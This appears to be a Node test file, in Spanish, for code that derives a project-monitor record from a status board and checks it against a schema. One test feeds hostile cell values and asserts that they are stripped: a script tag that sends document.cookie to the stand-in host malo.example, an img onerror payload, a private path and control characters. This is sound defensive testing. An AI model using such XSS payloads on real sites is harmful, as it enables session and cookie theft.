// `monitor-6` en la derivacion: `dueno` (mapa fijo en codigo), `fase` y `siguiente` (rearmados del TABLERO, solo filas de desarrollo) y [010] con un TABLERO inventado.
// La corrida pasa por el validador REAL: lo que se arma no puede salir de la forma cerrada. Datos inventados.
import test from 'node:test';
import assert from 'node:assert/strict';
import { derivarMonitor } from '../../recolector/monitor.mjs';
import { parsearTablero } from '../../recolector/fuente-tablero.mjs';
import { congelar } from '../../recolector/resultado.mjs';
import { validarMonitor } from '../../sitio/esquema/validar-monitor.mjs';
import { MONITOR_VERSION, DUENO_DE_PROYECTO } from '../../sitio/esquema/monitor-esquema.mjs';
import { MINUTO_MS } from '../../recolector/constantes.mjs';

const AHORA = Date.parse('2027-03-18T16:00:00Z');
const PUNTA = '1d4f8a2c6e90b3175d2a9c48f6e01b73a5c9d824';
const CABECERA = '| Área | Iniciativa | Estado | Próximo hito | Fecha | Bloqueo | Ficha |\n| --- | --- | --- | --- | --- | --- | --- |\n';
const hace = (min) => AHORA - min * MINUTO_MS;
const leidos = ({ commits = [] } = {}) => congelar({
  bandeja: [], historial: [], commits: { commits, puntas: { codigo: PUNTA } }, despliegues: [],
  sesiones: { registros: [], mensajes: [], actividad: {} },
});
const derivar = (tabla, extra = {}) => derivarMonitor({ leidos: leidos(extra), tablero: parsearTablero(`${CABECERA}${tabla}`, { ahoraMs: AHORA }), ahoraMs: AHORA });
const filaDe = (m, id) => m.proyectos.find((p) => p.id === id);
const validar = (m) => { const r = validarMonitor(JSON.stringify(m)); assert.equal(r.ok, true, r.codigo); return r.monitor; };
const FILA_010 = '| IDC | [010] Vigía Social | Arranque · fase A en construcción · Fulano revisa | PR 1 de la fase A · Mengano | — | — | x |\n';

test('el esquema que sale es monitor-6 y cada fila de proyecto trae dueno, fase y siguiente', () => {
  const { monitor } = derivar('');
  assert.equal(monitor.esquema, MONITOR_VERSION);
  assert.equal(monitor.esquema, 'monitor-6');
  for (const p of monitor.proyectos) assert.ok(['dueno', 'fase', 'siguiente'].every((k) => Object.hasOwn(p, k)), p.id);
  validar(monitor);
});

test('dueno: 002, 006 y 007 son Fabrica PI; 008, Fabrica Inv; 009, Fabrica Cerebro; 010, Fabrica Vigia — con o sin TABLERO', () => {
  for (const tabla of ['', FILA_010]) {
    const { monitor } = derivar(tabla);
    const esperado = { '002': 'Fábrica PI', '006': 'Fábrica PI', '007': 'Fábrica PI', '008': 'Fábrica Inv', '009': 'Fábrica Cerebro', '010': 'Fábrica Vigía' };
    assert.deepEqual(Object.fromEntries(monitor.proyectos.filter((p) => p.dueno !== null).map((p) => [p.id, p.dueno])), esperado);
    assert.deepEqual({ ...DUENO_DE_PROYECTO }, esperado);
    validar(monitor);
  }
});

test('dueno: el TABLERO no puede poner ni cambiar el dueño (viene solo del mapa en codigo); las demas filas van en null', () => {
  const tabla = [
    '| IDC | [009] Cerebro inventado | Fase A · dueño Fulano | PR 1 | — | — | Fábrica Social |',
    '| IDC | Negocio inventado A | Arranque · fase A | PR 2 de la fase B | — | — | x |',
    '| CGR | Tema inventado B | Fase C en construcción | PR 3 | — | — | x |',
    '| INV | Ahorro inventado | Arranque · fase D | PR 4 | — | — | x |',
    '| IDC | [099] Proyecto sin codigo oficial | Fase E | PR 5 | — | — | x |',
  ].join('\n');
  const { monitor } = derivar(tabla);
  assert.equal(filaDe(monitor, '009').dueno, 'Fábrica Cerebro');
  const otras = monitor.proyectos.filter((p) => !Object.hasOwn(DUENO_DE_PROYECTO, p.id));
  assert.ok(otras.length >= 3, 'hay filas que no son de desarrollo');
  for (const p of otras) assert.deepEqual([p.dueno, p.fase, p.siguiente], [null, null, null], p.id);
  validar(monitor);
});

test('fase y siguiente salen rearmados del TABLERO solo en las filas de desarrollo', () => {
  const { monitor } = derivar([
    '| IDC | [009] Cerebro inventado | Fase B en construcción por Fulano | PR 7 de la fase B por Mengano | — | — | x |',
    '| IDC | [002] Protección Infantil | Arranque | PR 2 | — | — | x |',
    '| IDC | [006] BI | En pausa | Fase A | — | — | x |',
  ].join('\n'));
  assert.deepEqual([filaDe(monitor, '009').fase, filaDe(monitor, '009').siguiente], ['Fase B en construcción', 'PR 7 de la fase B']);
  assert.deepEqual([filaDe(monitor, '002').fase, filaDe(monitor, '002').siguiente], ['Arranque', 'PR 2']);
  assert.deepEqual([filaDe(monitor, '006').fase, filaDe(monitor, '006').siguiente], [null, null]);
  assert.deepEqual([filaDe(monitor, '007').fase, filaDe(monitor, '007').siguiente], [null, null], 'sin fila en el TABLERO');
  validar(monitor);
});

test('una fila INV que lleva un codigo de desarrollo no presta su fase ni su siguiente a la fila de desarrollo (B-5 sigue)', () => {
  const { monitor } = derivar('| INV | [009] Ahorro inventado | Fase C en construcción | PR 9 de la fase C | 5-ene | — | x |');
  assert.deepEqual([filaDe(monitor, '009').fase, filaDe(monitor, '009').siguiente], [null, null]);
  validar(monitor);
});

test('[010] con un TABLERO inventado: «Vigia Social», EN_CURSO, fase «Arranque · fase A en construccion», dueño «Fabrica Vigia», siguiente «PR 1 de la fase A», etapa SIN_DATO', () => {
  const { monitor } = derivar(FILA_010);
  const f = filaDe(monitor, '010');
  assert.equal(f.titulo, 'Vigía Social');
  assert.equal(f.codigo, '[010]');
  assert.equal(f.estado, 'EN_CURSO');
  assert.equal(f.fase, 'Arranque · fase A en construcción');
  assert.equal(f.dueno, 'Fábrica Vigía');
  assert.equal(f.siguiente, 'PR 1 de la fase A');
  assert.deepEqual(f.etapa, { valor: null, origen: 'sin_dato', hace_min: null }, 'el contrato no inventa etapa');
  assert.equal(JSON.stringify(monitor).includes('Fulano'), false);
  assert.equal(JSON.stringify(monitor).includes('Mengano'), false);
  validar(monitor);
});

test('con etapa SIN_DATO y fase, el dato queda en la fila (la pagina puede mostrar la fase en vez de «SIN DATO»); la etapa sigue sin inventarse', () => {
  for (const id of ['002', '006', '007']) {
    const { monitor } = derivar(`| IDC | [${id}] Titulo inventado | Fase D | PR 3 de la fase D | — | — | x |`, { commits: [{ repo: 'codigo', carpeta: '002-2026-PROTECCION-INFANTIL', ms: hace(12), autoSync: false }] });
    const f = filaDe(monitor, id);
    assert.equal(f.fase, 'Fase D');
    assert.deepEqual(f.etapa, { valor: null, origen: 'sin_dato', hace_min: null }, `${id} sigue sin etapa, tenga o no commits`);
    validar(monitor);
  }
});

test('texto HOSTIL en Estado y en Proximo hito: nada sale fuera de la forma cerrada y el monitor pasa el validador', () => {
  const celdas = [
    'Fase A en construcción por Fulano de Tal', 'Arranque · fase A · pagar $9.876.543 a Fulano', 'Fase B /Users/fulano/privado/ficha.md', '<script>fetch("//malo.example/?"+document.cookie)</script>',
    'Fase C\u202e\u2066 por Fulano', 'Arranque\x00 · fase D\u0001', `Fase E ${'\u0301'.repeat(300)}`, 'Fase F 👾 💥 \ud83d', 'PR 1 de la fase A\nFulano', 'PR 2 <img src=x onerror=alert(1)>', `Fase A ${'x'.repeat(1024 * 1024)}`,
  ];
  for (const celda of celdas) {
    const { monitor } = derivar(`| IDC | [009] Cerebro inventado | ${celda} | ${celda} | — | — | x |`);
    const bytes = JSON.stringify(monitor);
    const f = filaDe(monitor, '009');
    for (const prohibido of ['Fulano', '9.876.543', '/Users', 'malo.example', 'onerror', '<script', '👾']) assert.equal(bytes.includes(prohibido), false, `${prohibido} en ${JSON.stringify(celda.slice(0, 30))}`);
    assert.ok(f.fase === null || /^(Arranque|Fase [A-F]( en construcción)?|Arranque · fase [A-F]( en construcción)?)$/.test(f.fase), String(f.fase));
    assert.ok(f.siguiente === null || /^PR [1-9][0-9]{0,3}( de la fase [A-F])?$/.test(f.siguiente), String(f.siguiente));
    validar(monitor);
  }
  assert.equal(filaDe(derivar('| IDC | [009] Cerebro inventado | Fase A en construcción por Fulano | — | — | — | x |').monitor, '009').fase, 'Fase A en construcción');
});

test('un evento de commit de [008] ya no lleva el proyecto «008» (la lista de eventos es la publica): sale con proyecto null y el monitor entero valida', () => {
  const { monitor } = derivar('', { commits: [{ repo: 'codigo', carpeta: '008-2026-INVERSIONES', ms: hace(20), autoSync: false }, { repo: 'codigo', carpeta: '009-2026-CEREBRO-IDC', ms: hace(30), autoSync: false }] });
  const commits = monitor.eventos.filter((e) => e.tipo === 'COMMIT');
  assert.equal(commits.length, 2, 'los dos commits siguen en la tira');
  assert.deepEqual(commits.map((e) => e.proyecto).sort(), ['009', null].sort());
  assert.equal(monitor.eventos.some((e) => e.proyecto === '008'), false);
  validar(monitor);
});
